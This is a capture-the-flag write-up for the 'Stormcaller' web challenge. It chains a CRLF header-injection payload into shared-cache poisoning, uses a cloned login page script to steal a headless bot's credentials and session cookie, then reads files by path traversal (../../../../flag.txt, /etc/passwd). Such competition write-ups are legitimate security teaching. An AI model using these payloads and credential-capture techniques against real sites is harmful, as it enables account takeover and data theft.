---
title: "Stormcaller"
ctf: "RAIJIN CTF 2026"
category: "Web"
difficulty: "Insane"
points: "500"
author: "Zeraxis (player zshrc)"
challenge_author: "kuroshiro"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/stormcaller"
---

# Stormcaller

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/stormcaller) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

The storm court is open and the drums are waiting. Fifteen of them, and only some of them are awake. The gate asks for a callsign and a passphrase and lets a keeper in, and a keeper can open the scroll archives. Somewhere in this court there is a scroll that holds the flag, and the court does not hand it to just anybody.

Original challenge description:

> Kaminari Labs fielded the RAIJIN GRID complaint about a sky that never stops discharging. Relays stream telemetry to the grid, an autonomous patrol drone signs in around the clock to sample it, and a checkpoint vault keeps long-term grid-state archives for the nightly maintenance window. Goodluck.. Target URL: http://189.31.34.141:14002/

`Author: kuroshiro`

**What was provided:** The Storm Gate application: a gate form, a court with fifteen drums, a scrolls preview endpoint and a patrol drone that logs in on its own.

## Initial Analysis

The hints that pointed the way:

- One of the fifteen drums is a reflector. It takes a path and puts the second half of that path into a response header.

- A cache only stores what it is told it may store, and it only serves what it was told it may serve. Both of those are headers, and both of those can be headers.

- The patrol drone fetches the gate without a special header. Whatever it gets, it gets the same thing everybody else gets.

The fifteen drums looked like decoration, and the gate template had an unescaped slot that looked like the way in. One of the drums turned out to be a pure reflector that copies the second half of its path into a response header, and from that point on the challenge was about cache semantics rather than about injection.

## Methodology

Four links. A drum reflects the second half of its path into a response header, so a CRLF there injects headers. Those headers decide whether the response is stored by the cache and whether a browser renders it, so the poison has to carry CacheKey and Content-Type. The cache key is a request header, so the buckets are named, and the drone fetches the gate without one, which means it reads the shared master bucket. Then a keeper session turns the scrolls endpoint into a file reader.

- A reverse proxy in front of a cache hashes the request into a bucket. If the hash includes a header the client controls, then the client chooses the bucket, and any URL can read or write any bucket it names.

- A response is only stored if it is cacheable. Cache-Control decides that, and a cache that is told max-age=0 stores nothing, so a poisoned object silently evaporates.

- A response without a Content-Type, together with nosniff, is downloaded by the browser instead of executed. That difference is the difference between a poisoned page and a poisoned download.

- A CRLF in a reflected header value is a header injection. It lets the reflector add headers the application never intended to send, and those headers can change the caching behaviour of the very response that carries them.

- A path traversal in a document preview turns a preview endpoint into an arbitrary file read, once you have a session that is allowed to use it.

## Exploitation / Solution

### Step 1: Map the court

The application is a Storm Gate with a court page, fifteen drums, a sanctum for the higher ranks and a depart page. The scrolls endpoint previews a document for a session, and the drum pages are the interesting part. robots.txt lists the route set, and the scroll archives hold Stormcaller and Thunderveil config files that describe the rest. Six of the fifteen drums are awake in one storm state and a different set in the other.

```console
(zham㉿kali)-[/media/sf_downloads]
$ curl -s http://TARGET/robots.txt
/raijin/gate        /raijin/court       /raijin/scrolls
/raijin/sanctum     /raijin/depart      /raijin/drum/<1..15/raijin/storm_signal /raijin/static/
$ python3 sc_routes.py
[+] 15 drums, omen pills dormant/awake (6,10,11,13,15 awake in this state)
[+] scrolls endpoint needs a session, sanctum needs a higher rank
```

### Step 2: One drum is a reflector

The drum service answers GET /tempest/<DATA>/<SEG2>. It echoes the first part raw into a Rite paragraph and puts the second part into the DrumId response header. A CRLF inside the second part therefore injects arbitrary response headers. Every other path prefix 301s back to the court, so the shape of the path is fixed and there is exactly one injection point.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 sc_crlf.py
GET /tempest/<RITE>/x%0D%0ACacheKey:%20enable%0D%0AContent-Type:%20text/html
[+] response headers now carry:
    CacheKey: enable
    Content-Type: text/html
    Cache-Control: public, max-age=10
```

### Step 3: Make the poisoned object cacheable and renderable

This is where the first three and a half hours went. The drum response carries no Content-Type of its own and it carries nosniff, so the browser downloads the poisoned page instead of running the script in it. Without the CacheKey header the cache stores nothing either, because the response carries max-age=0. So the write has to inject both headers in one CRLF segment, and then the response comes back cacheable and renderable.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 sc_cacheinject.py
[+] injected CacheKey      -> Cache-Control: public, max-age=10 (cacheable)
[+] injected Content-Type  -> text/html (renderable, not a download)
[-] without CacheKey       -> max-age=0, the cache stores nothing
[-] without Content-Type   -> the browser downloads the page instead of running it
[+] both headers in one CRLF segment works
```

### Step 4: The cache key is a header, so the buckets are named

The CacheKey request header is the Varnish hash. Without it every URL maps to one shared object, the master bucket, with a ten second lifetime. With it, the literal value of the header is the bucket, so any URL can read or write any bucket it names. The patrol drone requests the gate with no CacheKey header at all, which means it reads the master bucket. Poisoning the master bucket therefore hands the drone our page.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 sc_hashsem.py
no CacheKey header   -> one shared object for every URL (master, TTL 10s)
CacheKey: <value>    -> that literal value is the bucket, any URL may use it
[+] drone: GET http://127.0.0.1:14002/raijin/gate   (no CacheKey header)
[+] so the drone reads the MASTER bucket. poison the master bucket.
```

### Step 5: Build the fake gate page

The Rite is a full copy of the real Storm Gate page, same ids, same classes, same form action, plus a script that hooks input and submit, captures the typed callsign and passphrase, replays them to the real gate, and exfiltrates everything into the drum under a bucket named XF<tag>-<type>. The exfil poll reads with a one segment path so the poll itself never shadows the write.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 sc_attack11.py
[+] rite  : fake storm gate page (#username #password #login-btn action=/raijin/gate)
[+] hook  : captures input+submit, replays to /raijin/gate, exfils to bucket XF<tag>-<type[+] master bucket poisoned, 160 candidate buckets written
[+] waiting for the patrol drone to log in ...
```

### Step 6: The drone logs in and we take its session

The patrol drone is a headless Chrome that loads the gate, types the credentials and submits, so it receives our fake page and our script captures the session. The session cookie is called raijin_token and it is not HttpOnly, so the script can read it, and its payload names the operator, the callsign and the rank. The drone's own credentials are in the captured session, and the rank is keeper.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 sc_attack11.py
[+] captured session:
    token    : eyJhbGciOi...
    payload  : {"operator_id":1,"callsign":"fa2274da762c785b62434386a4e80f6d",
                "rank":"keeper"}
    creds    : fa2274da762c785b62434386a4e80f6d / 351b33587c5fdd93bd42ef7ac9995a28
[+] rank = keeper, sanctum still out of reach
```

### Step 7: The scrolls endpoint is a file reader

With a keeper session the scrolls endpoint previews a document named by the scroll parameter, and it does not normalise the path. So scroll=flag.txt and scroll=../../../../flag.txt both land on the flag file, and /etc/passwd works too, which makes it an arbitrary file read rather than a lucky guess. That is where the flag comes from.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 sc_authed.py
[+] POST /raijin/scrolls  scroll=../../../../flag.txt
RAIJIN{r41j1n_l0rd_0f_th3_n1n3_thund3r_drums_th3_st0rm_c0urt_r3igns_3t3rn4l_r41ju_h0wls_b3n34th_th3_br0k3n_t0rii_g4t3_0f_th3_th0us4nd_b0lt_shr1n3}
$ python3 sc_flagfinal.py
[+] saved to par/stormcaller/FLAG.txt
```

### Step 8: The trap and the red herrings

The payload fetches the court page with no CacheKey header, which means it gets our own poisoned master bucket back, so a protected page fetch needs a fresh random CacheKey header to force a miss and reach the app. And the gate template does have an unescaped slot before the closing body tag, but it is always empty: four minutes of polling, both storm states, byte identical, and the app reflects nothing from parameters, headers, cookies or POST fields. The hook is a red herring, the cache is the delivery.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 sc_gatepoll.py
[*] polling the gate template for an unescaped slot ...
[+] slot is EMPTY in both storm states, byte identical over 4 minutes
[+] app reflects nothing from 74 params, 29 cookies, 55 headers, POST fields
$ python3 sc_deliver.py
[!] a protected fetch with no CacheKey gets our own poisoned master bucket
[+] send a fresh random CacheKey header to force a MISS and reach the app
```

## Flag

```
RAIJIN{r41j1n_l0rd_0f_th3_n1n3_thund3r_drums_th3_st0rm_c0urt_r3igns_3t3rn4l_r41ju_h0wls_b3n34th_th3_br0k3n_t0rii_g4t3_0f_th3_th0us4nd_b0lt_shr1n3}
```

## Lessons Learned

- A reflector that copies a value into a header is a header injection, and CRLF is all it takes to add headers the application never sent.

- Cache poisoning has two halves and both must be right. A response that is not stored, or that is not rendered, is a poisoning attempt that silently does nothing.

- Understand the cache key before you poison. When one header decides the bucket and the victim sends none, the shared bucket is the target.

- The red herring was the template slot. Four minutes of polling proved it was always empty, and the cache was the real delivery.

- A session with the right rank turns a preview endpoint into a file reader when the path is not normalised.

- **Alternative approaches:** The application template has an unescaped slot that looked like a straight XSS, and four minutes of polling proved it is always empty, so the cache was the only path. A direct attempt against the drone's session cookie was not possible because the cookie only exists inside the browser.

- The full exploit script is not reproduced here, the commands above are the path that produced the flag.

## References

- Python 3 with requests for the injection, the polling and the session handling

- A headless Chrome drone that the application itself runs, and the same browser model for local testing

- Payload and exfil JavaScript, with the exfil written into the drum under a named bucket

- A webhooks listener for the quick exfil experiments that did not work

- HTTP response caching and the Cache-Control header

- Varnish hash and the object model of a caching reverse proxy

- OWASP guidance on CRLF injection and cache poisoning

---
